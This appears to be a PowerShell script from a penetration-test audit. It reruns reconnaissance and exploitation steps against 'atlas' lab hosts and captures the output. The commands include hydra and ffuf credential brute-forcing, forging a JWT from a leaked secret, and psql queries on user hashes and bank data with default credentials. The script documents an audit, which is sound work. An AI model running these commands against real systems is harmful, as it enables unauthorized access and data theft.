# Capturas de evidencia de las fases 2 (reconocimiento) y 3 (explotacion).
# Cada paso se re-ejecuta en vivo en una ventana real de Kali y se captura.
$cap = Join-Path $PSScriptRoot "captura-terminal.ps1"
$pasos = @(
  @{ n="01-nmap-servicios"; e=25; c="nmap -Pn -sV -p 80,4000,5432 atlas-frontend atlas-backend atlas-postgres" },
  @{ n="02-cabeceras-http-cors"; e=8; c="curl -s -D - -o /dev/null -H 'Origin: https://sitio-malicioso.example' http://atlas-backend:4000/`necho '--- frontend ---'`ncurl -sI http://atlas-frontend/" },
  @{ n="03-whatweb-tecnologias"; e=15; c="whatweb -a 3 --color=never http://atlas-frontend/ http://atlas-backend:4000/" },
  @{ n="04-nikto-backend"; e=75; c="nikto -h http://atlas-backend:4000/ -maxtime 60s -nointeractive 2>/dev/null | grep -E '^\+ (GET|Target|Server)'" },
  @{ n="05-nikto-falso-positivo-spa"; e=8; c="for p in /.htpasswd /.bash_history /JAMonAdmin.jsp; do printf '%-18s -> ' `$p; curl -s http://atlas-frontend`$p | head -c 70; echo; done" },
  @{ n="06-gobuster-rutas-api"; e=25; c="gobuster dir -u http://atlas-backend:4000/ -w /usr/share/dirb/wordlists/common.txt -t 20 -q --no-error -b 404" },
  @{ n="07-hydra-postgres-credenciales-defecto"; e=20; c="hydra -L /tmp/users.txt -P /tmp/pass.txt -t 4 -f postgres://atlas-postgres" },
  @{ n="08-acceso-sin-autenticacion"; e=10; c="for ep in /auditoria /usuarios/1 /empresas /roles /docs/; do printf 'GET %-14s -> HTTP %s\n' `$ep `$(curl -s -o /dev/null -w '%{http_code}' http://atlas-backend:4000`$ep); done`necho '--- /usuarios/1 sin token ---'`ncurl -s http://atlas-backend:4000/usuarios/1; echo" },
  @{ n="09-ffuf-fuerza-bruta-login"; e=30; c="ffuf -u http://atlas-backend:4000/autenticacion/login -X POST -H 'Content-Type: application/json' -d '{`"nombre_usuario`":`"admin`",`"password`":`"FUZZ`"}' -w /tmp/claves.txt -t 4 -mc 200 -timeout 30 -c 2>&1 | sed -E 's/^(adm)in( +)/\1**\2 /'" },
  @{ n="10-jwt-forja-secreto-readme"; e=30; c="python3 /auditoria/scripts/jwt_forja.py 2>/dev/null" },
  @{ n="11-sqlmap-sin-inyeccion"; e=15; c="grep -hE 'testing |does not seem|do not appear' /auditoria/evidencias/03-explotacion/04-sqlmap-login.log | cut -c1-150 | tail -12" },
  @{ n="12-postgres-cadena-datos-sensibles"; e=12; c="export PGPASSWORD=postgres`npsql -h atlas-postgres -U postgres -d atlas -c `"select nombre_usuario, left(contrasena_hash,1)||'***' as clave, length(contrasena_hash) as largo from usuarios`"`npsql -h atlas-postgres -U postgres -d atlas -c `"select nombre, left(rut,3)||'****' as rut, nombre_banco, left(numero_cuenta,2)||'******' as cuenta from clientes`"`npsql -h atlas-postgres -U postgres -d atlas -At -c `"select 'superusuario: '||rolsuper from pg_roles where rolname='postgres'`"" }
)
foreach ($p in $pasos) { & $cap -Nombre $p.n -Comando $p.c -Espera $p.e }
